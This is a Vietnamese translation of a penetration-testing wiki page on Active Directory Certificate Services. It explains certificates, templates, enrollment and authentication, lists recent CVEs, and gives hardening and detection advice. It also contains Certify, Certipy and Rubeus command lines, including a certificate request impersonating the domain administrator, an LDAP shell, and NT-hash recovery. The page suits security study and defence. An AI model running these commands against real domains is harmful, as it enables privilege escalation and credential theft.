# <span class="translation-source-anchor" id="ad-certificates"></span>Chứng chỉ AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Giới thiệu

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Các thành phần của chứng chỉ

- **Chủ thể** của chứng chỉ cho biết chủ sở hữu chứng chỉ.
- **Khóa công khai** được ghép cặp với một khóa được giữ bí mật để liên kết chứng chỉ với chủ sở hữu hợp pháp.
- **Thời hạn hiệu lực**, được xác định bởi các ngày **NotBefore** và **NotAfter** , cho biết khoảng thời gian chứng chỉ có hiệu lực.
- **Số sê-ri** duy nhất do Tổ chức phát hành chứng chỉ (CA) cấp giúp nhận diện từng chứng chỉ.
- **Bên phát hành** là CA đã cấp chứng chỉ.
- **SubjectAlternativeName** cho phép bổ sung tên cho chủ thể, giúp tăng tính linh hoạt trong việc nhận diện.
- **Các ràng buộc cơ bản** xác định chứng chỉ dành cho CA hay thực thể cuối và quy định các hạn chế sử dụng.
- **Mục đích sử dụng khóa mở rộng (EKU)** xác định các mục đích cụ thể của chứng chỉ, chẳng hạn như ký mã hoặc mã hóa email, thông qua các Định danh đối tượng (OID).
- **Thuật toán chữ ký** chỉ định phương thức ký chứng chỉ.
- **Chữ ký**, được tạo bằng khóa riêng của bên phát hành, đảm bảo tính xác thực của chứng chỉ.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Các lưu ý đặc biệt

- **Tên thay thế của chủ thể (SAN)** mở rộng phạm vi áp dụng của chứng chỉ cho nhiều danh tính, điều này rất quan trọng đối với các máy chủ có nhiều tên miền. Quy trình cấp chứng chỉ an toàn là yếu tố thiết yếu để tránh nguy cơ bị kẻ tấn công mạo danh bằng cách thao túng thông số SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Tổ chức phát hành chứng chỉ (CA) trong Active Directory (AD)

AD CS nhận diện các chứng chỉ CA trong một rừng AD thông qua các vùng chứa được chỉ định, mỗi vùng chứa đảm nhiệm một vai trò riêng:<sup>[[4]](#references)</sup>

- Vùng chứa **Certification Authorities** lưu giữ chứng chỉ CA gốc đáng tin cậy.
- Vùng chứa **Enrolment Services** cung cấp thông tin về CA doanh nghiệp và các mẫu chứng chỉ của chúng.
- Đối tượng **NTAuthCertificates** bao gồm các chứng chỉ CA được phép dùng cho xác thực AD.
- Vùng chứa **AIA (Authority Information Access)** hỗ trợ xác thực chuỗi chứng chỉ bằng các chứng chỉ CA trung gian và CA chéo.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Nhận chứng chỉ: Luồng yêu cầu chứng chỉ của máy khách

1. Quy trình yêu cầu bắt đầu bằng việc máy khách tìm một CA doanh nghiệp.
2. Sau khi tạo cặp khóa công khai-riêng tư, một CSR được tạo, chứa khóa công khai và các thông tin khác.
3. CA đánh giá CSR dựa trên các mẫu chứng chỉ hiện có và cấp chứng chỉ theo quyền của mẫu.
4. Sau khi phê duyệt, CA ký chứng chỉ bằng khóa riêng của mình rồi gửi lại cho máy khách.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Mẫu chứng chỉ

Được xác định trong AD, các mẫu này quy định cài đặt và quyền cấp chứng chỉ, bao gồm EKU được phép và quyền đăng ký hoặc chỉnh sửa, những yếu tố thiết yếu để quản lý quyền truy cập vào dịch vụ chứng chỉ.<sup>[[4]](#references)</sup>

**Phiên bản lược đồ mẫu rất quan trọng.** Các mẫu **v1** cũ (chẳng hạn mẫu **WebServer** tích hợp sẵn) thiếu một số cơ chế thực thi hiện đại. Nghiên cứu **ESC15/EKUwu** cho thấy trên **mẫu v1**, người yêu cầu có thể nhúng **Chính sách ứng dụng/EKU** vào CSR; các giá trị này được **ưu tiên hơn** EKU được cấu hình trong mẫu, cho phép cấp chứng chỉ xác thực máy khách, tác nhân đăng ký, hoặc ký mã chỉ với quyền đăng ký. Ưu tiên dùng **mẫu v2/v3**, loại bỏ hoặc thay thế các mẫu v1 mặc định, đồng thời giới hạn chặt chẽ EKU theo mục đích dự kiến.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Đăng ký chứng chỉ

Quy trình đăng ký chứng chỉ bắt đầu khi quản trị viên **tạo mẫu chứng chỉ**, sau đó mẫu được Cơ quan cấp chứng chỉ (CA) doanh nghiệp **công bố** . Việc này giúp máy khách có thể đăng ký mẫu; để thực hiện, hãy thêm tên mẫu vào trường `certificatetemplates` của một đối tượng Active Directory.<sup>[[4]](#references)</sup>

Để máy khách yêu cầu chứng chỉ, cần cấp **quyền đăng ký** . Các quyền này được xác định bằng bộ mô tả bảo mật trên mẫu chứng chỉ và trên chính CA doanh nghiệp. Phải cấp quyền ở cả hai nơi thì yêu cầu mới thành công.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Quyền đăng ký mẫu

Các quyền này được chỉ định thông qua Mục nhập kiểm soát truy cập (ACE), trong đó nêu chi tiết các quyền như:<sup>[[4]](#references)</sup>

- Quyền **Certificate-Enrollment** và **Certificate-AutoEnrollment** , mỗi quyền gắn với một GUID cụ thể.
- **ExtendedRights**, cho phép tất cả các quyền mở rộng.
- **FullControl/GenericAll**, cấp toàn quyền kiểm soát mẫu.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Quyền đăng ký trên CA doanh nghiệp

Các quyền của CA được nêu trong bộ mô tả bảo mật của nó, có thể truy cập qua bảng điều khiển quản lý Cơ quan cấp chứng chỉ. Một số cài đặt thậm chí cho phép người dùng có ít đặc quyền truy cập từ xa, điều này có thể gây ra rủi ro bảo mật.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Các biện pháp kiểm soát cấp phát bổ sung

Có thể áp dụng một số biện pháp kiểm soát, chẳng hạn như:<sup>[[4]](#references)</sup>

- **Phê duyệt của người quản lý**: Đưa yêu cầu vào trạng thái chờ cho đến khi người quản lý chứng chỉ phê duyệt.
- **Tác nhân đăng ký và chữ ký được ủy quyền**: Xác định số chữ ký cần có trên CSR và các OID Chính sách ứng dụng bắt buộc.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Các phương thức yêu cầu chứng chỉ

Có thể yêu cầu cấp chứng chỉ thông qua:<sup>[[4]](#references)</sup>

1. **Giao thức đăng ký chứng chỉ máy khách Windows** (MS-WCCE), sử dụng giao diện DCOM.
2. **Giao thức từ xa ICertPassage** (MS-ICPR), thông qua named pipe hoặc TCP/IP.
3. **Giao diện web đăng ký chứng chỉ**, khi đã cài đặt vai trò Certificate Authority Web Enrollment.
4. **Dịch vụ đăng ký chứng chỉ** (CES), kết hợp với dịch vụ Certificate Enrollment Policy (CEP).
5. **Dịch vụ đăng ký thiết bị mạng** (NDES) dành cho thiết bị mạng, sử dụng Giao thức đăng ký chứng chỉ đơn giản (SCEP).

Người dùng Windows cũng có thể yêu cầu cấp chứng chỉ thông qua giao diện đồ họa (`certmgr.msc` hoặc `certlm.msc`) hay công cụ dòng lệnh (`certreq.exe` hoặc lệnh `Get-Certificate` trong PowerShell).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Xác thực chứng chỉ

Active Directory (AD) hỗ trợ xác thực bằng chứng chỉ, chủ yếu sử dụng các giao thức **Kerberos** và **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Quy trình xác thực Kerberos

Trong quy trình xác thực Kerberos, yêu cầu của người dùng về Ticket Granting Ticket (TGT) được ký bằng **khóa riêng tư** của chứng chỉ người dùng. Bộ điều khiển miền thực hiện một số bước xác thực yêu cầu này, bao gồm kiểm tra **tính hợp lệ**, **đường dẫn** và **trạng thái thu hồi** của chứng chỉ. Các bước xác thực còn bao gồm việc xác minh chứng chỉ đến từ nguồn đáng tin cậy và xác nhận tổ chức phát hành có trong **kho chứng chỉ NTAUTH**. Nếu các bước xác thực thành công, TGT sẽ được cấp. Đối tượng **`NTAuthCertificates`** trong AD, nằm tại:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

là thành phần trọng yếu để thiết lập độ tin cậy cho việc xác thực bằng chứng chỉ.<sup>[[4]](#references)</sup>

Kể từ khi triển khai **KB5014754** , việc xác thực chứng chỉ Kerberos hiện đại chủ yếu xoay quanh **mức độ mạnh của ánh xạ**, chứ không chỉ là EKU.<sup>[[2]](#references)</sup> Trong các forest đã được tăng cường bảo mật:

- Chứng chỉ chỉ có **SAN UPN/DNS** có thể không còn đủ để đăng nhập.
- KDC ưu tiên **liên kết mạnh**, thường là **phần mở rộng bảo mật SID** (`1.3.6.1.4.1.311.25.2`) hoặc ánh xạ tường minh mạnh trong `altSecurityIdentities`.
- Nếu chứng chỉ thiếu ánh xạ mạnh, DC ghi nhật ký **Kdcsvc Event ID 39/41** ở chế độ tương thích và từ chối xác thực ở chế độ thực thi.
- Trong các chuỗi tấn công kết hợp, **ESC9/ESC16** rất đáng lưu ý vì chúng loại bỏ phần mở rộng SID khỏi chứng chỉ được cấp; sau đó, kẻ vận hành dựa vào ánh xạ tường minh hoặc định dạng SID trong URL SAN nếu chuỗi tấn công đó hỗ trợ.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Xác thực Secure Channel (Schannel)

Schannel hỗ trợ các kết nối TLS/SSL an toàn; trong quá trình bắt tay, máy khách trình chứng chỉ và nếu chứng chỉ được xác thực thành công thì quyền truy cập sẽ được cấp.<sup>[[5]](#references)</sup> Việc ánh xạ chứng chỉ với tài khoản AD có thể sử dụng hàm **S4U2Self** của Kerberos hoặc **Tên thay thế chủ thể (SAN)** của chứng chỉ, cùng một số phương thức khác.<sup>[[4]](#references)</sup>

Schannel cũng là phương án dự phòng thiết thực khi không có **PKINIT** . Ví dụ: nếu bộ điều khiển miền không có chứng chỉ **Đăng nhập bằng thẻ thông minh** phù hợp, công cụ `certipy auth`/PKINIT có thể không lấy được TGT, nhưng chứng chỉ đó vẫn có thể dùng để xác thực và thực hiện các thao tác LDAP qua **LDAPS** hoặc **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Liệt kê Dịch vụ Chứng chỉ AD

Có thể liệt kê các dịch vụ chứng chỉ của AD thông qua truy vấn LDAP, qua đó tiết lộ thông tin về **Các Tổ chức Phát hành Chứng chỉ (CA) cấp doanh nghiệp** và cấu hình của chúng. Bất kỳ người dùng nào đã xác thực trong miền đều có thể truy cập mà không cần quyền đặc biệt.<sup>[[4]](#references)</sup> Các công cụ như **[Certify](https://github.com/GhostPack/Certify)** và **[Certipy](https://github.com/ly4k/Certipy)** được dùng để liệt kê và đánh giá lỗ hổng trong các môi trường AD CS.<sup>[[6]](#references)</sup>

Các lệnh sử dụng những công cụ này gồm:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Các tùy chọn liệt kê của Certify và PKINIT với Rubeus

Các biến thể lệnh Certify sau đây giữ nguyên bộ lọc và tùy chọn đầu ra riêng biệt.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus cũng có thể dùng chứng chỉ PFX được bảo vệ bằng mật khẩu để xác thực PKINIT và yêu cầu TGT. Tùy chọn `/getcredentials` yêu cầu một vé dịch vụ U2U và tìm cách khôi phục mã băm NT của tài khoản:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Để tìm hiểu về việc lạm dụng mẫu và CA dành riêng cho ESC, xem [Nâng cấp đặc quyền trong miền AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Các lỗ hổng gần đây và bản cập nhật bảo mật (2022–2025)

| Năm | ID / Tên | Tác động | Điểm chính cần lưu ý |
|------|-----------|--------|----------------|
| 2022 | Lỗ hổng **CVE-2022-26923** – “Certifried” / ESC6 | *Nâng cấp đặc quyền* bằng cách giả mạo chứng chỉ tài khoản máy trong quá trình PKINIT. | Bản vá được đưa vào các bản cập nhật bảo mật ngày **10 tháng 5 năm 2022** . Các biện pháp kiểm tra và kiểm soát ánh xạ mạnh được giới thiệu qua **KB5014754**; hiện nay các môi trường cần ở chế độ *Thực thi đầy đủ* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Thực thi mã từ xa* trong các vai trò AD CS Web Enrollment (certsrv) và CES. | Số lượng PoC công khai còn hạn chế, nhưng các thành phần IIS dễ bị tấn công thường được phơi lộ trong mạng nội bộ. Bản vá được phát hành vào đợt Patch Tuesday **tháng 7 năm 2023** .  |
| 2024 | **CVE-2024-49019** – “EKUwu” / ESC15 | Với **mẫu v1**, người yêu cầu có quyền đăng ký có thể nhúng **Chính sách ứng dụng/EKU** vào CSR; các giá trị này được ưu tiên hơn EKU của mẫu, tạo ra chứng chỉ xác thực máy khách, đại diện đăng ký hoặc ký mã. | Đã có bản vá kể từ ngày **12 tháng 11 năm 2024**. Hãy thay thế hoặc nâng cấp các mẫu v1 (ví dụ: WebServer mặc định), giới hạn EKU theo mục đích và hạn chế quyền đăng ký. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Lộ trình tăng cường bảo mật của Microsoft (KB5014754)

Microsoft đã triển khai theo ba giai đoạn (Tương thích → Kiểm tra → Thực thi) để chuyển xác thực chứng chỉ Kerberos khỏi các ánh xạ ngầm định yếu. Kể từ **ngày 11 tháng 2 năm 2025**, bộ điều khiển miền tự động chuyển sang **Chế độ thực thi đầy đủ** nếu giá trị sổ đăng ký `StrongCertificateBindingEnforcement` chưa được đặt. Sau đó, Microsoft đã cập nhật lộ trình để vẫn cho phép quay về chế độ tương thích cho đến bản cập nhật bảo mật ngày **9 tháng 9 năm 2025** .<sup>[[2]](#references)</sup> Quản trị viên nên:

1. Cài bản vá cho tất cả DC và máy chủ AD CS (tháng 5 năm 2022 trở lên).
2. Theo dõi Event ID 39/41 để phát hiện ánh xạ yếu trong giai đoạn *Kiểm tra* .
3. Cấp lại chứng chỉ xác thực máy khách có **tiện ích mở rộng SID** mới hoặc cấu hình ánh xạ thủ công mạnh trước khi chế độ thực thi chặn các ánh xạ yếu.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Ghi chú dành cho người vận hành các khu rừng miền được tăng cường bảo mật

- Trong môi trường từ năm 2025 trở đi, **chỉ ESC1/ESC6 không còn là toàn bộ câu chuyện** . Nếu yêu cầu chứng chỉ cho một principal khác, bạn thường cũng cần một tạo tác ánh xạ mạnh, chẳng hạn như tiện ích mở rộng SID hoặc ánh xạ tường minh.
- **ESC15 (EKUwu)** chủ yếu hữu ích trong các môi trường chưa được vá, vì nó biến các mẫu **v1** vô hại như **WebServer** thành chứng chỉ có khả năng xác thực hoặc làm tác nhân đăng ký bằng cách chèn **Chính sách ứng dụng**. Kerberos PKINIT vẫn đánh giá EKU, nhưng **LDAP Schannel** cũng xét đến Chính sách ứng dụng, khiến hành vi lạm dụng dựa trên LDAP vẫn đáng lưu tâm.<sup>[[1]](#references)</sup>
- **ESC16** là một thiết lập áp dụng trên toàn CA: nếu CA tắt tiện ích mở rộng bảo mật SID trên toàn cục, mọi chứng chỉ được cấp sẽ có xu hướng quay về hành vi ánh xạ yếu hơn, trừ khi chuỗi tấn công chèn SID bằng một định dạng khác được hỗ trợ.
- **Các quyền ESC7 là những quyền riêng biệt:** quyền cấp `ManageCA` có thể cho phép thay đổi các thiết đặt như `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), trong khi `ManageCertificates` chi phối việc phê duyệt yêu cầu. Quyền Từ chối tường minh đối với quyền của người quản lý chứng chỉ có thể chặn đường phê duyệt đó ngay cả khi cũng có quyền Cho phép; hãy đánh giá ACL CA hiệu lực trước khi kết hợp các thiết đặt và mẫu. Xem [đánh giá ACL CA của Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Cải tiến khả năng phát hiện và tăng cường bảo mật

* **Cảm biến AD CS của Defender for Identity (2023–2024)** hiện cung cấp các đánh giá trạng thái bảo mật cho ESC1–ESC8/ESC11 và tạo cảnh báo theo thời gian thực, chẳng hạn như *“Cấp chứng chỉ bộ điều khiển miền cho một máy không phải bộ điều khiển miền”* (ESC8) và *“Ngăn đăng ký chứng chỉ với Chính sách ứng dụng tùy ý”* (ESC15). Đảm bảo triển khai cảm biến trên tất cả máy chủ AD CS để tận dụng các tính năng phát hiện này.<sup>[[3]](#references)</sup>
* Tắt hoặc giới hạn nghiêm ngặt tùy chọn **“Cung cấp trong yêu cầu”** trên tất cả mẫu; ưu tiên xác định rõ các giá trị SAN/EKU.
* Loại bỏ **Mọi mục đích** hoặc **Không có EKU** khỏi các mẫu, trừ khi thực sự cần thiết (giải quyết các tình huống ESC2).
* Yêu cầu **phê duyệt của người quản lý** hoặc quy trình Tác nhân đăng ký chuyên biệt đối với các mẫu nhạy cảm (ví dụ: WebServer / CodeSigning).
* Giới hạn đăng ký web (`certsrv`) và các điểm cuối CES/NDES trong mạng đáng tin cậy hoặc đặt sau cơ chế xác thực bằng chứng chỉ máy khách.
* Bắt buộc mã hóa đăng ký RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) để giảm thiểu ESC11 (chuyển tiếp RPC). Cờ này **được bật theo mặc định**, nhưng thường bị tắt để hỗ trợ các máy khách cũ, khiến nguy cơ chuyển tiếp xuất hiện trở lại.
* Bảo mật **các điểm cuối đăng ký dựa trên IIS** (CES/Certsrv): tắt NTLM nếu có thể hoặc yêu cầu HTTPS + Extended Protection để chặn các cuộc tấn công chuyển tiếp ESC8.

Đánh giá ESC11 trên máy chủ đang chạy CA; đó có thể là máy chủ thành viên miền chứ không phải bộ điều khiển miền. Đọc `InterfaceFlags` của CA đang hoạt động trong `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; nếu không đọc được hoặc không tìm thấy giá trị thì kết quả là chưa xác định, không phải bằng chứng rằng mã hóa RPC đã bị tắt. Bit `IF_ENFORCEENCRYPTICERTREQUEST` không được bật là một manh mối về cấu hình; vẫn cần có điểm cuối RPC đăng ký có thể truy cập, thông tin xác thực có thể bị cưỡng ép và mẫu chứng chỉ có thể sử dụng. Với ESC8, chỉ có thử thách NTLM qua HTTP là chưa đủ: hãy xác nhận có điểm cuối đăng ký đang hoạt động.

---

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [EKUwu: Không chỉ là một ESC AD CS khác](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: Các thay đổi về xác thực dựa trên chứng chỉ trên bộ điều khiển miền Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Đánh giá tình trạng bảo mật chứng chỉ - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: Lạm dụng Active Directory Certificate Services](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Xác thực ứng dụng khách SSL/TLS là gì và hoạt động như thế nào?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
